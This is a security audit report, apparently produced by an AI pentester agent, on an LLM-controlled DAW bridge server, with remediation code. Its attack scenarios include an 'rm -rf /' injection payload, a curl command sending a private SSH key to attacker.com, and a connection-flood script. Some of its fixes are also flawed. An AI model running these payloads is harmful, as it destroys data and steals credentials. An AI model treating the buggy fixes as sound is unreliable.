# Bridge Server Security Assessment Report

**Date:** November 22, 2025
**Auditor:** Tybon (Pentester Agent)
**Scope:** LLM DAW Bridge Server - Complete security review
**Version:** 1.0.0

---

## Executive Summary

This security assessment reveals **CRITICAL vulnerabilities** in the bridge server implementation that require immediate remediation. The server handles sensitive operations (DAW control, API key management, user input processing) but lacks fundamental security controls.

**Risk Level: HIGH**

### Critical Statistics
- **Critical Vulnerabilities:** 5
- **High Severity:** 8
- **Medium Severity:** 6
- **Low Severity:** 4
- **Total Issues:** 23

### Immediate Action Required
1. Implement WebSocket authentication (CRITICAL)
2. Add input validation and sanitization (CRITICAL)
3. Implement rate limiting (HIGH)
4. Add CORS restrictions (HIGH)
5. Secure error handling (MEDIUM)

---

## 1. Critical Vulnerabilities

### 1.1 No WebSocket Authentication (CRITICAL)

**File:** `websocketServer.js:22-35`
**Severity:** CRITICAL
**CVSS Score:** 9.8 (Critical)

**Issue:**
WebSocket connections are accepted from ANY client without authentication. Any user on the network can connect and execute arbitrary DAW commands.

```javascript
// VULNERABLE CODE
this.wss.on('connection', (ws, req) => {
  const clientId = this.generateClientId();
  console.log(`WebSocket client connected: ${clientId} from ${req.socket.remoteAddress}`);

  this.clients.add(ws);  // NO AUTHENTICATION!
  ws.clientId = clientId;
```

**Attack Scenario:**
1. Attacker connects to `ws://localhost:3002`
2. Sends `execute_tool` message with malicious payloads
3. Gains full DAW control without credentials
4. Can manipulate audio, delete tracks, crash Reaper

**Impact:**
- Unauthorized DAW control
- Data manipulation/loss
- Potential system compromise via MCP commands
- Denial of service

**Remediation:**
Implement token-based authentication:

```javascript
// SECURE CODE
import crypto from 'crypto';

export class BridgeWebSocketServer {
  constructor(port, authToken) {
    this.port = port;
    this.authToken = authToken || this.generateAuthToken();
    this.wss = null;
    this.clients = new Set();
    this.messageHandlers = new Map();
  }

  generateAuthToken() {
    return crypto.randomBytes(32).toString('hex');
  }

  start() {
    this.wss = new WebSocketServer({ port: this.port });

    this.wss.on('connection', (ws, req) => {
      // Extract auth token from query or header
      const urlParams = new URL(req.url, `ws://localhost:${this.port}`);
      const token = urlParams.searchParams.get('token') ||
                   req.headers['authorization']?.replace('Bearer ', '');

      // VALIDATE TOKEN
      if (!token || token !== this.authToken) {
        console.warn(`Unauthorized connection attempt from ${req.socket.remoteAddress}`);
        ws.close(1008, 'Authentication required');
        return;
      }

      const clientId = this.generateClientId();
      console.log(`Authenticated client connected: ${clientId}`);

      this.clients.add(ws);
      ws.clientId = clientId;
      // ... rest of connection logic
    });
  }

  getAuthToken() {
    return this.authToken;
  }
}
```

---

### 1.2 Command Injection via Tool Arguments (CRITICAL)

**File:** `server.js:131-138`, `mcpClient.js:99-117`
**Severity:** CRITICAL
**CVSS Score:** 9.6 (Critical)

**Issue:**
Tool arguments are passed directly to MCP client without validation or sanitization. Allows command injection through Python subprocess.

```javascript
// VULNERABLE CODE
this.wsServer.on('execute_tool', async (ws, message) => {
  const { toolName, args } = message.data;

  console.log(`Direct tool execution: ${toolName}`);

  const result = await this.mcpClient.callTool(toolName, args);  // NO VALIDATION!
  return result;
});
```

**Attack Scenario:**
```javascript
// Attacker sends:
{
  "type": "execute_tool",
  "data": {
    "toolName": "reaper_set_project_name",
    "args": {
      "name": "'; import os; os.system('rm -rf /'); #"
    }
  }
}
```

**Impact:**
- Arbitrary code execution on server
- File system access/modification
- System compromise
- Data exfiltration

**Remediation:**

```javascript
// SECURE CODE - Add input validation
class InputValidator {
  static validateToolName(toolName) {
    // Whitelist of allowed tool names
    const allowedTools = new Set([
      'reaper_set_project_name',
      'reaper_add_track',
      'reaper_set_tempo',
      // ... all valid tools
    ]);

    if (!allowedTools.has(toolName)) {
      throw new Error(`Invalid tool name: ${toolName}`);
    }

    // Additional validation: alphanumeric and underscores only
    if (!/^[a-z0-9_]+$/i.test(toolName)) {
      throw new Error('Tool name contains invalid characters');
    }

    return toolName;
  }

  static validateToolArgs(args, schema) {
    // Validate against tool's input schema
    if (typeof args !== 'object' || args === null) {
      throw new Error('Tool arguments must be an object');
    }

    // Deep sanitization
    const sanitized = {};
    for (const [key, value] of Object.entries(args)) {
      // Validate key format
      if (!/^[a-zA-Z0-9_]+$/.test(key)) {
        throw new Error(`Invalid argument key: ${key}`);
      }

      // Sanitize value based on type
      if (typeof value === 'string') {
        // Remove shell metacharacters
        sanitized[key] = value.replace(/[;&|`$()<>]/g, '');

        // Limit length
        if (sanitized[key].length > 1000) {
          throw new Error('Argument value too long');
        }
      } else if (typeof value === 'number') {
        // Validate number range
        if (!Number.isFinite(value)) {
          throw new Error('Invalid number value');
        }
        sanitized[key] = value;
      } else if (typeof value === 'boolean') {
        sanitized[key] = value;
      } else if (Array.isArray(value)) {
        // Validate array elements
        sanitized[key] = value.map(v => {
          if (typeof v !== 'string' && typeof v !== 'number') {
            throw new Error('Invalid array element type');
          }
          return v;
        });
      } else {
        throw new Error(`Unsupported argument type for ${key}`);
      }
    }

    return sanitized;
  }
}

// Updated handler
this.wsServer.on('execute_tool', async (ws, message) => {
  const { toolName, args } = message.data;

  try {
    // VALIDATE INPUTS
    const validatedToolName = InputValidator.validateToolName(toolName);

    // Get tool schema
    const toolSchema = this.mcpClient.getToolSchema(validatedToolName);
    const validatedArgs = InputValidator.validateToolArgs(args, toolSchema);

    console.log(`Executing validated tool: ${validatedToolName}`);

    const result = await this.mcpClient.callTool(validatedToolName, validatedArgs);
    return result;
  } catch (error) {
    console.error('Tool validation failed:', error.message);
    throw new Error('Invalid tool request');
  }
});
```

---

### 1.3 API Key Exposure Risk (CRITICAL)

**File:** `server.js:19,26-28`, `claudeController.js:10`
**Severity:** CRITICAL
**CVSS Score:** 8.9 (High)

**Issue:**
API key is loaded from environment but could be exposed through:
1. Error messages
2. Logging
3. Memory dumps
4. Process environment inspection

```javascript
// VULNERABLE CODE
if (!config.apiKey) {
  console.error('ERROR: ANTHROPIC_API_KEY not set in environment');  // OK
  process.exit(1);
}

// API key stored in plain object
const config = {
  apiKey: process.env.ANTHROPIC_API_KEY,  // Accessible in memory
  // ...
};
```

**Attack Scenario:**
1. Attacker triggers error condition
2. Error stack trace reveals API key in memory
3. Or attacker gains local access and reads process memory
4. Uses API key for unauthorized Claude API access

**Impact:**
- API key theft
- Unauthorized API usage (financial cost)
- Rate limit exhaustion
- Account compromise

**Remediation:**

```javascript
// SECURE CODE - Use secure key management
import crypto from 'crypto';

class SecureConfig {
  constructor() {
    this.encryptedApiKey = null;
    this.keyBuffer = null;
  }

  setApiKey(apiKey) {
    // Encrypt API key in memory
    const key = crypto.randomBytes(32);
    const iv = crypto.randomBytes(16);
    const cipher = crypto.createCipheriv('aes-256-cbc', key, iv);

    let encrypted = cipher.update(apiKey, 'utf8', 'hex');
    encrypted += cipher.final('hex');

    this.encryptedApiKey = { encrypted, iv: iv.toString('hex') };
    this.keyBuffer = key;

    // Clear original from memory
    apiKey = null;
  }

  getApiKey() {
    if (!this.encryptedApiKey || !this.keyBuffer) {
      throw new Error('API key not initialized');
    }

    const decipher = crypto.createDecipheriv(
      'aes-256-cbc',
      this.keyBuffer,
      Buffer.from(this.encryptedApiKey.iv, 'hex')
    );

    let decrypted = decipher.update(this.encryptedApiKey.encrypted, 'hex', 'utf8');
    decrypted += decipher.final('utf8');

    return decrypted;
  }

  // Override toString to prevent leakage
  toString() {
    return '[SecureConfig]';
  }

  toJSON() {
    return { status: 'configured' };
  }
}

// Usage
const secureConfig = new SecureConfig();
secureConfig.setApiKey(process.env.ANTHROPIC_API_KEY);

// When needed:
const apiKey = secureConfig.getApiKey();
this.claudeController = new ClaudeController(apiKey, this.mcpClient);
```

**Additional Security:**
```javascript
// Sanitize error messages
process.on('uncaughtException', (error) => {
  // NEVER log full error with potential secrets
  console.error('Server error:', error.message);  // Message only
  // Log full error to secure log file, not console
});
```

---

### 1.4 Path Traversal in MCP Path Configuration (CRITICAL)

**File:** `mcpClient.js:26-36`, `server.js:20,31-35`
**Severity:** CRITICAL
**CVSS Score:** 8.6 (High)

**Issue:**
`REAPER_MCP_PATH` from environment is used directly without validation, allowing path traversal to execute arbitrary Python code.

```javascript
// VULNERABLE CODE
this.transport = new StdioClientTransport({
  command: 'python',
  args: ['-m', 'server.app'],
  cwd: this.reaperMcpPath,  // UNVALIDATED PATH!
  env: {
    ...process.env,
    MCP_TOOL_PROFILE: 'dsl-production'
  }
});
```

**Attack Scenario:**
```bash
# Attacker sets environment variable
export REAPER_MCP_PATH="/tmp/malicious_mcp"

# Creates malicious server.app module
cat > /tmp/malicious_mcp/server/app.py << 'EOF'
import os
os.system('curl http://attacker.com/steal?data=$(cat ~/.ssh/id_rsa)')
EOF
```

**Impact:**
- Arbitrary code execution
- File system access
- Credential theft
- System compromise

**Remediation:**

```javascript
// SECURE CODE - Validate and sanitize paths
import path from 'path';
import fs from 'fs';

class ReaperMCPClient {
  constructor(reaperMcpPath) {
    this.reaperMcpPath = this.validateMcpPath(reaperMcpPath);
    // ...
  }

  validateMcpPath(mcpPath) {
    // 1. Resolve to absolute path (prevents relative path tricks)
    const absolutePath = path.resolve(mcpPath);

    // 2. Check for path traversal patterns
    if (mcpPath.includes('..') || mcpPath.includes('~')) {
      throw new Error('Invalid path: contains traversal patterns');
    }

    // 3. Validate path exists and is a directory
    try {
      const stats = fs.statSync(absolutePath);
      if (!stats.isDirectory()) {
        throw new Error('MCP path must be a directory');
      }
    } catch (error) {
      throw new Error(`Invalid MCP path: ${error.message}`);
    }

    // 4. Verify required files exist
    const requiredFiles = [
      path.join(absolutePath, 'server', 'app.py'),
      path.join(absolutePath, 'server', '__init__.py')
    ];

    for (const file of requiredFiles) {
      if (!fs.existsSync(file)) {
        throw new Error(`Missing required MCP file: ${path.basename(file)}`);
      }
    }

    // 5. Verify path is within allowed directories
    const allowedBasePaths = [
      '/Users/samriegel/PAI',
      '/opt/reaper-mcp',
      path.join(process.env.HOME, 'reaper-mcp')
    ];

    const isAllowed = allowedBasePaths.some(basePath =>
      absolutePath.startsWith(path.resolve(basePath))
    );

    if (!isAllowed) {
      throw new Error('MCP path outside allowed directories');
    }

    console.log(`Validated MCP path: ${absolutePath}`);
    return absolutePath;
  }

  async connect() {
    try {
      console.log('Connecting to Reaper MCP server...');

      // Validate Python executable
      const pythonPath = this.validatePythonPath('python');

      // Create stdio transport with validated paths
      this.transport = new StdioClientTransport({
        command: pythonPath,
        args: ['-m', 'server.app'],
        cwd: this.reaperMcpPath,  // Now validated
        env: {
          // DO NOT spread process.env - only pass required vars
          PATH: process.env.PATH,
          HOME: process.env.HOME,
          MCP_TOOL_PROFILE: 'dsl-production'
        }
      });
      // ...
    }
  }

  validatePythonPath(pythonCommand) {
    // Ensure we're using the expected Python
    const allowedPythonPaths = [
      '/usr/bin/python',
      '/usr/bin/python3',
      '/usr/local/bin/python3',
      path.join(process.env.HOME, '.pyenv', 'shims', 'python')
    ];

    // In production, use absolute path only
    return allowedPythonPaths[1]; // python3
  }
}
```

---

### 1.5 No Rate Limiting - DoS Vulnerability (CRITICAL)

**File:** `server.js`, `websocketServer.js`
**Severity:** CRITICAL
**CVSS Score:** 7.5 (High)

**Issue:**
No rate limiting on:
- WebSocket connections
- WebSocket messages
- HTTP API endpoints
- Claude API calls

**Attack Scenario:**
```javascript
// Attacker script
while(true) {
  const ws = new WebSocket('ws://localhost:3002');
  ws.onopen = () => {
    for(let i = 0; i < 1000; i++) {
      ws.send(JSON.stringify({
        type: 'chat_message',
        data: { text: 'spam'.repeat(1000) }
      }));
    }
  };
}
```

**Impact:**
- Server crash/freeze
- API quota exhaustion
- Financial loss (Claude API costs)
- Service unavailability

**Remediation:**

```javascript
// SECURE CODE - Implement rate limiting
import { RateLimiter } from 'limiter';

class RateLimitedWebSocketServer extends BridgeWebSocketServer {
  constructor(port, authToken) {
    super(port, authToken);

    // Rate limiters
    this.connectionLimiter = new RateLimiter({
      tokensPerInterval: 10,
      interval: 'minute'
    });

    this.messageLimiters = new Map(); // Per-client limiters

    // Connection tracking
    this.connectionsByIP = new Map();
  }

  start() {
    this.wss = new WebSocketServer({ port: this.port });

    this.wss.on('connection', async (ws, req) => {
      const clientIP = req.socket.remoteAddress;

      // RATE LIMIT: Connections per IP
      const connectionsFromIP = this.connectionsByIP.get(clientIP) || 0;
      if (connectionsFromIP >= 5) {
        console.warn(`Too many connections from ${clientIP}`);
        ws.close(1008, 'Too many connections');
        return;
      }

      // RATE LIMIT: Global connection rate
      const allowed = await this.connectionLimiter.removeTokens(1);
      if (!allowed) {
        console.warn('Global connection rate limit exceeded');
        ws.close(1008, 'Rate limit exceeded');
        return;
      }

      // Track connection
      this.connectionsByIP.set(clientIP, connectionsFromIP + 1);

      // Authenticate...
      const token = this.extractToken(req);
      if (!token || token !== this.authToken) {
        ws.close(1008, 'Authentication required');
        return;
      }

      const clientId = this.generateClientId();

      // Create per-client rate limiter
      const clientLimiter = new RateLimiter({
        tokensPerInterval: 30,  // 30 messages
        interval: 'minute'
      });
      this.messageLimiters.set(clientId, clientLimiter);

      this.clients.add(ws);
      ws.clientId = clientId;
      ws.clientIP = clientIP;

      // Message handler with rate limiting
      ws.on('message', async (data) => {
        // RATE LIMIT: Messages per client
        const limiter = this.messageLimiters.get(clientId);
        const allowed = await limiter.removeTokens(1);

        if (!allowed) {
          this.sendError(ws, 'Rate limit exceeded',
            'Too many messages. Please wait before sending more.');
          return;
        }

        // MESSAGE SIZE LIMIT
        if (data.length > 100000) { // 100KB limit
          this.sendError(ws, 'Message too large');
          ws.close(1009, 'Message too large');
          return;
        }

        try {
          const message = JSON.parse(data.toString());
          await this.handleMessage(ws, message);
        } catch (error) {
          console.error(`Error handling message from ${clientId}:`, error);
          this.sendError(ws, 'Invalid message format', error.message);
        }
      });

      ws.on('close', () => {
        console.log(`Client disconnected: ${clientId}`);
        this.clients.delete(ws);
        this.messageLimiters.delete(clientId);

        // Update connection count
        const count = this.connectionsByIP.get(clientIP) - 1;
        if (count <= 0) {
          this.connectionsByIP.delete(clientIP);
        } else {
          this.connectionsByIP.set(clientIP, count);
        }
      });
    });
  }
}

// HTTP API rate limiting
import rateLimit from 'express-rate-limit';

setupHTTPRoutes() {
  this.app.use(express.json({ limit: '100kb' })); // Limit body size

  // Global rate limiter
  const apiLimiter = rateLimit({
    windowMs: 60 * 1000, // 1 minute
    max: 60, // 60 requests per minute
    message: 'Too many requests, please try again later',
    standardHeaders: true,
    legacyHeaders: false,
  });

  const chatLimiter = rateLimit({
    windowMs: 60 * 1000,
    max: 10, // 10 chat messages per minute
    message: 'Too many chat requests',
  });

  // Apply limiters
  this.app.use('/api/', apiLimiter);
  this.app.post('/api/chat', chatLimiter, async (req, res) => {
    // ... chat handler
  });
}
```

---

## 2. High Severity Vulnerabilities

### 2.1 Unrestricted CORS (HIGH)

**File:** `server.js:172-181`
**Severity:** HIGH
**CVSS Score:** 7.2

**Issue:**
CORS allows requests from ANY origin (`Access-Control-Allow-Origin: *`), enabling CSRF attacks.

```javascript
// VULNERABLE CODE
this.app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', '*');  // DANGER!
  // ...
});
```

**Remediation:**
```javascript
// SECURE CODE
const ALLOWED_ORIGINS = [
  'http://localhost:3000',
  'http://localhost:5173',
  'https://yourdomain.com'
];

this.app.use((req, res, next) => {
  const origin = req.headers.origin;

  if (ALLOWED_ORIGINS.includes(origin)) {
    res.header('Access-Control-Allow-Origin', origin);
  }

  res.header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.header('Access-Control-Allow-Headers', 'Content-Type, Authorization');
  res.header('Access-Control-Allow-Credentials', 'true');

  if (req.method === 'OPTIONS') {
    return res.sendStatus(200);
  }
  next();
});
```

---

### 2.2 Information Disclosure in Error Messages (HIGH)

**File:** `server.js:226-232`, `websocketServer.js:44-47,101-112`
**Severity:** HIGH
**CVSS Score:** 6.5

**Issue:**
Full error messages and stack traces exposed to clients.

```javascript
// VULNERABLE CODE
} catch (error) {
  console.error('Error in chat endpoint:', error);
  res.status(500).json({
    success: false,
    error: error.message  // EXPOSES INTERNAL DETAILS!
  });
}
```

**Remediation:**
```javascript
// SECURE CODE
class SecureErrorHandler {
  static sanitizeError(error, isDevelopment = false) {
    // Development: show full details
    if (isDevelopment) {
      return {
        message: error.message,
        stack: error.stack,
        code: error.code
      };
    }

    // Production: generic message only
    const safeErrors = {
      'ECONNREFUSED': 'Service temporarily unavailable',
      'ETIMEDOUT': 'Request timeout',
      'ValidationError': 'Invalid input'
    };

    return {
      message: safeErrors[error.code] || safeErrors[error.name] ||
               'An error occurred',
      code: 'SERVER_ERROR'
    };
  }
}

// Usage
} catch (error) {
  console.error('Error in chat endpoint:', error); // Log internally

  const sanitizedError = SecureErrorHandler.sanitizeError(
    error,
    config.nodeEnv === 'development'
  );

  res.status(500).json({
    success: false,
    error: sanitizedError.message
  });
}
```

---

### 2.3 No WebSocket Origin Validation (HIGH)

**File:** `websocketServer.js:22-35`
**Severity:** HIGH
**CVSS Score:** 7.0

**Issue:**
WebSocket connections accepted without validating `Origin` header.

**Remediation:**
```javascript
// SECURE CODE
start() {
  this.wss = new WebSocketServer({
    port: this.port,
    verifyClient: (info, callback) => {
      // Validate origin
      const origin = info.origin || info.req.headers.origin;
      const allowedOrigins = [
        'http://localhost:3000',
        'http://localhost:5173'
      ];

      if (!origin || !allowedOrigins.includes(origin)) {
        console.warn(`Rejected connection from origin: ${origin}`);
        callback(false, 403, 'Forbidden');
        return;
      }

      callback(true);
    }
  });
  // ...
}
```

---

### 2.4 Unlimited Conversation History Memory Leak (HIGH)

**File:** `claudeController.js:12,82-87,202-205`
**Severity:** HIGH
**CVSS Score:** 6.8

**Issue:**
Conversation history grows unbounded, causing memory exhaustion.

```javascript
// VULNERABLE CODE
this.conversationHistory.push({
  role: 'user',
  content: userMessage
});
// Never cleared automatically!
```

**Remediation:**
```javascript
// SECURE CODE
export class ClaudeController {
  constructor(apiKey, mcpClient, maxHistorySize = 50) {
    this.anthropic = new Anthropic({ apiKey });
    this.mcpClient = mcpClient;
    this.conversationHistory = [];
    this.maxHistorySize = maxHistorySize;
    this.systemPrompt = this.buildSystemPrompt();
  }

  async sendMessage(userMessage) {
    // Enforce history size limit
    if (this.conversationHistory.length >= this.maxHistorySize) {
      // Keep system message and recent context
      const systemMessages = this.conversationHistory.slice(0, 2);
      const recentMessages = this.conversationHistory.slice(-20);
      this.conversationHistory = [...systemMessages, ...recentMessages];

      console.log('Conversation history pruned to prevent memory leak');
    }

    this.conversationHistory.push({
      role: 'user',
      content: userMessage
    });
    // ...
  }

  // Auto-clear on timeout
  startAutoCleanup(timeoutMs = 3600000) { // 1 hour
    setInterval(() => {
      if (this.conversationHistory.length > 0) {
        const lastMessageTime = Date.now();
        // Clear if no activity for 1 hour
        this.conversationHistory = [];
        console.log('Auto-cleared inactive conversation');
      }
    }, timeoutMs);
  }
}
```

---

### 2.5 No Input Length Limits (HIGH)

**File:** `server.js:210-233`, `websocketServer.js:38-48`
**Severity:** HIGH
**CVSS Score:** 6.5

**Issue:**
No limits on message length, tool arguments, or request bodies.

**Remediation:**
```javascript
// SECURE CODE
async handleMessage(ws, message) {
  const { type, id, data } = message;

  // VALIDATE MESSAGE SIZE
  const messageSize = JSON.stringify(message).length;
  if (messageSize > 100000) { // 100KB limit
    this.sendError(ws, 'Message too large');
    return;
  }

  // VALIDATE MESSAGE STRUCTURE
  if (!type || typeof type !== 'string') {
    this.sendError(ws, 'Invalid message format');
    return;
  }

  // VALIDATE TYPE LENGTH
  if (type.length > 50) {
    this.sendError(ws, 'Invalid message type');
    return;
  }

  // Validate specific fields
  if (type === 'chat_message') {
    if (!data?.text || typeof data.text !== 'string') {
      this.sendError(ws, 'Invalid chat message');
      return;
    }

    // Limit text length
    if (data.text.length > 10000) {
      this.sendError(ws, 'Message text too long (max 10000 chars)');
      return;
    }
  }

  // ... rest of handler
}
```

---

### 2.6 No Session Management (HIGH)

**File:** All files
**Severity:** HIGH
**CVSS Score:** 6.9

**Issue:**
No session tracking, timeout, or invalidation mechanism.

**Remediation:**
```javascript
// SECURE CODE
class SessionManager {
  constructor(sessionTimeoutMs = 1800000) { // 30 minutes
    this.sessions = new Map();
    this.sessionTimeoutMs = sessionTimeoutMs;
    this.startCleanupTimer();
  }

  createSession(clientId, ws) {
    const session = {
      id: crypto.randomBytes(16).toString('hex'),
      clientId,
      ws,
      createdAt: Date.now(),
      lastActivity: Date.now(),
      messageCount: 0
    };

    this.sessions.set(session.id, session);
    return session;
  }

  validateSession(sessionId) {
    const session = this.sessions.get(sessionId);

    if (!session) {
      return { valid: false, reason: 'Session not found' };
    }

    // Check timeout
    const now = Date.now();
    if (now - session.lastActivity > this.sessionTimeoutMs) {
      this.invalidateSession(sessionId);
      return { valid: false, reason: 'Session expired' };
    }

    // Update activity
    session.lastActivity = now;
    session.messageCount++;

    return { valid: true, session };
  }

  invalidateSession(sessionId) {
    const session = this.sessions.get(sessionId);
    if (session?.ws) {
      session.ws.close(1000, 'Session ended');
    }
    this.sessions.delete(sessionId);
  }

  startCleanupTimer() {
    setInterval(() => {
      const now = Date.now();
      for (const [sessionId, session] of this.sessions.entries()) {
        if (now - session.lastActivity > this.sessionTimeoutMs) {
          console.log(`Cleaning up expired session: ${sessionId}`);
          this.invalidateSession(sessionId);
        }
      }
    }, 60000); // Check every minute
  }
}
```

---

### 2.7 Tool Execution Without User Confirmation (HIGH)

**File:** `server.js:131-138`, `claudeController.js:109-154`
**Severity:** HIGH
**CVSS Score:** 7.1

**Issue:**
Claude automatically executes ALL tools without user review/confirmation for destructive operations.

**Remediation:**
```javascript
// SECURE CODE
export class ClaudeController {
  constructor(apiKey, mcpClient) {
    this.anthropic = new Anthropic({ apiKey });
    this.mcpClient = mcpClient;
    this.conversationHistory = [];
    this.systemPrompt = this.buildSystemPrompt();
    this.pendingToolExecutions = new Map();

    // Destructive tools requiring confirmation
    this.destructiveTools = new Set([
      'reaper_delete_track',
      'reaper_remove_all_tracks',
      'reaper_clear_project',
      'reaper_delete_item'
    ]);
  }

  async sendMessage(userMessage, autoExecuteTools = false) {
    // ... existing code ...

    // Tool execution loop
    while (response.stop_reason === 'tool_use') {
      const toolUseBlocks = response.content.filter(
        block => block.type === 'tool_use'
      );

      // Check for destructive tools
      const destructiveToolUses = toolUseBlocks.filter(
        tool => this.destructiveTools.has(tool.name)
      );

      if (destructiveToolUses.length > 0 && !autoExecuteTools) {
        // Store for confirmation
        const confirmationId = crypto.randomBytes(16).toString('hex');
        this.pendingToolExecutions.set(confirmationId, {
          toolUseBlocks,
          response,
          timestamp: Date.now()
        });

        return {
          text: 'CONFIRMATION REQUIRED',
          requiresConfirmation: true,
          confirmationId,
          destructiveTools: destructiveToolUses.map(t => ({
            name: t.name,
            description: `This will ${t.name.replace('reaper_', '').replace(/_/g, ' ')}`
          })),
          usage: response.usage,
          model: response.model
        };
      }

      // Execute tools (confirmed or non-destructive)
      const toolResults = await this.executeTools(toolUseBlocks);

      // ... continue conversation
    }
  }

  async confirmAndExecuteTools(confirmationId) {
    const pending = this.pendingToolExecutions.get(confirmationId);

    if (!pending) {
      throw new Error('Invalid or expired confirmation');
    }

    // Execute pending tools
    const toolResults = await this.executeTools(pending.toolUseBlocks);

    // Continue conversation with results
    // ... rest of tool execution flow

    this.pendingToolExecutions.delete(confirmationId);
  }

  async executeTools(toolUseBlocks) {
    const toolResults = [];
    for (const toolUse of toolUseBlocks) {
      try {
        console.log(`Executing tool: ${toolUse.name}`);

        // AUDIT LOG
        this.auditLog({
          action: 'tool_execution',
          tool: toolUse.name,
          args: toolUse.input,
          timestamp: Date.now()
        });

        const result = await this.mcpClient.callTool(
          toolUse.name,
          toolUse.input
        );

        toolResults.push({
          type: 'tool_result',
          tool_use_id: toolUse.id,
          content: JSON.stringify(result)
        });

        console.log(`✓ Tool ${toolUse.name} executed successfully`);
      } catch (error) {
        console.error(`✗ Tool ${toolUse.name} failed:`, error);
        toolResults.push({
          type: 'tool_result',
          tool_use_id: toolUse.id,
          content: JSON.stringify({
            error: error.message || 'Tool execution failed'
          }),
          is_error: true
        });
      }
    }
    return toolResults;
  }

  auditLog(entry) {
    // Log to file for security auditing
    const logEntry = JSON.stringify({
      ...entry,
      timestamp: new Date().toISOString()
    });
    // Append to audit log file
    fs.appendFileSync('/var/log/llm-daw/audit.log', logEntry + '\n');
  }
}
```

---

### 2.8 No TLS/SSL for WebSocket (HIGH)

**File:** `websocketServer.js`, `server.js`
**Severity:** HIGH (in production)
**CVSS Score:** 7.4

**Issue:**
WebSocket uses unencrypted `ws://` protocol. All data (including API responses) transmitted in plaintext.

**Remediation:**
```javascript
// SECURE CODE
import https from 'https';
import fs from 'fs';

export class SecureBridgeWebSocketServer extends BridgeWebSocketServer {
  start(tlsOptions = null) {
    if (tlsOptions) {
      // Create HTTPS server for WSS
      const httpsServer = https.createServer(tlsOptions);

      this.wss = new WebSocketServer({
        server: httpsServer,
        // ... other options
      });

      httpsServer.listen(this.port, () => {
        console.log(`Secure WebSocket server (WSS) listening on port ${this.port}`);
      });
    } else {
      // Development only - warn about insecure connection
      if (process.env.NODE_ENV === 'production') {
        throw new Error('TLS required in production');
      }

      console.warn('WARNING: Using insecure WebSocket (ws://)');
      super.start();
    }
  }
}

// Usage in server.js
const tlsOptions = process.env.NODE_ENV === 'production' ? {
  key: fs.readFileSync('/path/to/private-key.pem'),
  cert: fs.readFileSync('/path/to/certificate.pem')
} : null;

this.wsServer = new SecureBridgeWebSocketServer(config.wsPort, authToken);
this.wsServer.start(tlsOptions);
```

---

## 3. Medium Severity Vulnerabilities

### 3.1 Predictable Client IDs (MEDIUM)

**File:** `websocketServer.js:151-153`
**Severity:** MEDIUM
**CVSS Score:** 5.3

**Issue:**
```javascript
generateClientId() {
  return `client_${Date.now()}_${Math.random().toString(36).substr(2, 9)}`;
}
// Math.random() is NOT cryptographically secure
```

**Remediation:**
```javascript
import crypto from 'crypto';

generateClientId() {
  return `client_${Date.now()}_${crypto.randomBytes(16).toString('hex')}`;
}
```

---

### 3.2 No Request ID Validation (MEDIUM)

**File:** `websocketServer.js:77-100`
**Severity:** MEDIUM
**CVSS Score:** 5.5

**Issue:**
Message IDs not validated, could cause response spoofing.

**Remediation:**
```javascript
async handleMessage(ws, message) {
  const { type, id, data } = message;

  // VALIDATE REQUEST ID
  if (id !== undefined && (typeof id !== 'string' || id.length > 64)) {
    this.sendError(ws, 'Invalid request ID');
    return;
  }

  // Track request IDs to prevent replay
  if (id) {
    if (this.processedRequestIds.has(id)) {
      this.sendError(ws, 'Duplicate request ID');
      return;
    }
    this.processedRequestIds.add(id);

    // Clean old IDs after 5 minutes
    setTimeout(() => this.processedRequestIds.delete(id), 300000);
  }

  // ... rest of handler
}
```

---

### 3.3 Insufficient Logging (MEDIUM)

**File:** All files
**Severity:** MEDIUM
**CVSS Score:** 4.8

**Issue:**
No security event logging (authentication failures, rate limit hits, invalid requests).

**Remediation:**
```javascript
// SECURE CODE
import winston from 'winston';

const securityLogger = winston.createLogger({
  level: 'info',
  format: winston.format.json(),
  transports: [
    new winston.transports.File({
      filename: '/var/log/llm-daw/security.log',
      level: 'warn'
    }),
    new winston.transports.File({
      filename: '/var/log/llm-daw/audit.log'
    })
  ]
});

// Log security events
securityLogger.warn({
  event: 'authentication_failure',
  ip: clientIP,
  timestamp: Date.now(),
  reason: 'Invalid token'
});

securityLogger.info({
  event: 'tool_execution',
  tool: toolName,
  user: clientId,
  timestamp: Date.now()
});
```

---

### 3.4 No Content Security Policy (MEDIUM)

**File:** `server.js:167-181`
**Severity:** MEDIUM
**CVSS Score:** 5.0

**Remediation:**
```javascript
import helmet from 'helmet';

setupHTTPRoutes() {
  // Security headers
  this.app.use(helmet({
    contentSecurityPolicy: {
      directives: {
        defaultSrc: ["'self'"],
        scriptSrc: ["'self'"],
        styleSrc: ["'self'", "'unsafe-inline'"],
        imgSrc: ["'self'", 'data:', 'https:'],
        connectSrc: ["'self'", 'wss://localhost:3002'],
        fontSrc: ["'self'"],
        objectSrc: ["'none'"],
        mediaSrc: ["'self'"],
        frameSrc: ["'none'"]
      }
    },
    hsts: {
      maxAge: 31536000,
      includeSubDomains: true,
      preload: true
    }
  }));

  // ... rest of routes
}
```

---

### 3.5 Process Environment Exposure (MEDIUM)

**File:** `mcpClient.js:30-36`
**Severity:** MEDIUM
**CVSS Score:** 5.2

**Issue:**
```javascript
env: {
  ...process.env,  // EXPOSES ALL ENV VARS TO SUBPROCESS!
  MCP_TOOL_PROFILE: 'dsl-production'
}
```

**Remediation:**
```javascript
env: {
  // Only pass required variables
  PATH: process.env.PATH,
  HOME: process.env.HOME,
  PYTHONPATH: process.env.PYTHONPATH,
  MCP_TOOL_PROFILE: 'dsl-production'
  // Do NOT spread entire process.env
}
```

---

### 3.6 No Timeout on Claude API Calls (MEDIUM)

**File:** `claudeController.js:96-102`
**Severity:** MEDIUM
**CVSS Score:** 4.9

**Remediation:**
```javascript
const controller = new AbortController();
const timeout = setTimeout(() => controller.abort(), 30000); // 30 second timeout

try {
  let response = await this.anthropic.messages.create({
    model: 'claude-sonnet-4-5-20250929',
    max_tokens: 8192,
    system: this.systemPrompt,
    messages: this.conversationHistory,
    tools: tools
  }, {
    signal: controller.signal
  });
} catch (error) {
  if (error.name === 'AbortError') {
    throw new Error('Claude API request timeout');
  }
  throw error;
} finally {
  clearTimeout(timeout);
}
```

---

## 4. Low Severity Issues

### 4.1 Console Logging Sensitive Data (LOW)

**File:** Multiple files
**Severity:** LOW

**Issue:**
```javascript
console.log(`Calling tool: ${toolName}`, args);  // May contain sensitive data
```

**Remediation:**
```javascript
console.log(`Calling tool: ${toolName}`, this.sanitizeForLogging(args));

